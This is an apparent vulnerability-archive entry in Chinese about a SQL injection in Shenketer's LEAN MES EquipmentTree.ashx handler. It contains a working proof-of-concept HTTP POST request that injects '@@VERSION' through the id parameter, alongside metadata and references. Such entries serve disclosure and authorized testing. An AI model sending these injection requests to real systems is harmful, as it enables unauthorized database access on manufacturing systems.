---
title: 深科特 LEAN MES系统 EquipmentTree.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 深科特
product: lean-mes
published: '2025-10-24'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1981627337237729280
biupoc_url: https://poc.biu.life/ti/3SwQD_wp3oYVV8A79Cd9O0MPBaADi3Ne04dPdzQXQbq_Ia3hTYcazdXZuPmL_IooJtCrqXHT99Dhcf2IHTADb23QSsKYqNBq6eDNIH9SbCU4edp8Ayc
references:
- https://mrxn.net/jswz/lean-mes-EquipmentTree-sqli.html
- https://www.ddpoc.com/DVB-2025-10279.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://www.oscs1024.com/hd/MPS-ubjw-kq2a
---

# 深科特 LEAN MES系统 EquipmentTree.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3SwQD_wp3oYVV8A79Cd9O0MPBaADi3Ne04dPdzQXQbq_Ia3hTYcazdXZuPmL_IooJtCrqXHT99Dhcf2IHTADb23QSsKYqNBq6eDNIH9SbCU4edp8Ayc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：lean-mes
- **收录日期**：2025-10-24
- **PoC 状态**：Public

## 描述

深科特 LEAN MES系统 EquipmentTree.ashx SQL注入漏洞

## PoC

```http
POST /Handler/EquipmentTree.ashx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 12
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/59.0.1307.119 Safari/537.36

id=@@VERSION
```

独立文件：[`pocs/2025/2025_深科特-lean-mes系统-equipmenttree-ashx-sql注入漏洞.http`](../../pocs/2025/2025_深科特-lean-mes系统-equipmenttree-ashx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1981627337237729280
- https://mrxn.net/jswz/lean-mes-EquipmentTree-sqli.html
- https://www.ddpoc.com/DVB-2025-10279.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://www.oscs1024.com/hd/MPS-ubjw-kq2a
